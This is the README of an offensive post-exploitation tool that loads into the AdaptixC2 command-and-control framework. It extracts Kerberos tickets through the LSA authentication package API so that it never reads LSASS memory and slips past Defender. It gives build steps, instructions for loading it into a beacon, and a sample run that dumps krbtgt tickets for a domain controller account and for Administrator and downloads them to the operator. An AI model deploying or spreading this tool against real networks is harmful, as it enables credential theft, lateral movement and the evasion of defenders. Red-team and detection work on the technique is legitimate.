Kerberos ticket extractor that never touches LSASS memory. No `OpenProcess(lsass)`, no `MiniDumpWriteDump`, no `NtReadVirtualMemory`. It uses `LsaCallAuthenticationPackage` RPC to do what Winlogon and Credential Providers already do.

Tested on Windows Server 2025 with Defender active.

For a detailed writeup on how and why this works, see the [article](https://echoblancos.com/tradecraft/lsaphantom-lsass-less-kerberos-ticket-extraction).

## Usage

```
phantom_tickets [--list] [--all]
```

| Flag | Behavior |
|------|----------|
| (default) | List and dump all tickets from your current logon session as kirbi files |
| `--list` | List only, do not retrieve kirbi bytes |
| `--all`  | Walk all logon sessions (requires SeTcbPrivilege / SYSTEM) |

## Build

Requires mingw-w64 and [AdaptixC2 Extension-Kit](https://github.com/Adaptix-Framework/Extension-Kit) headers.

```bash
make
```

If your Extension-Kit is not at `../Extension-Kit/_include`:

```bash
make EXT_INCLUDE=/path/to/Extension-Kit/_include
```

Output: `_bin/phantom_tickets.x64.o`

## Load into AdaptixC2

1. Open Script Manager in the Adaptix client
2. Load `lsaphantom.axs`
3. Run `phantom_tickets` from any beacon

Downloaded kirbis end up in the Adaptix client's download folder.

## Example

```
beacon > phantom_tickets --all
[*] mode=dump  channel=trusted (SeTcbPrivilege)  kerb_pkg=2
[*] logon sessions discovered: 15

[+] session 00000000:000003e4  EVERYONEISADMIN\DC01$  ap=Negotiate  logon_type=5
    tickets: 2
    [0] dc01$@EVERYONEISADMIN.LOCAL  ->  krbtgt/EVERYONEISADMIN.LOCAL
        [+] kirbi downloaded (1534 bytes)
    [1] dc01$@EVERYONEISADMIN.LOCAL  ->  ldap/DC01.everyoneisadmin.local
        [+] kirbi downloaded (1683 bytes)

[+] session 00000000:000ab158  EVERYONEISADMIN\Administrator  ap=Kerberos  logon_type=2
    tickets: 1
    [0] Administrator@EVERYONEISADMIN.LOCAL  ->  krbtgt/EVERYONEISADMIN.LOCAL
        [+] kirbi downloaded (1624 bytes)

[*] done.  sessions_visited=13  tickets_seen=10  kirbi_downloaded=4
```
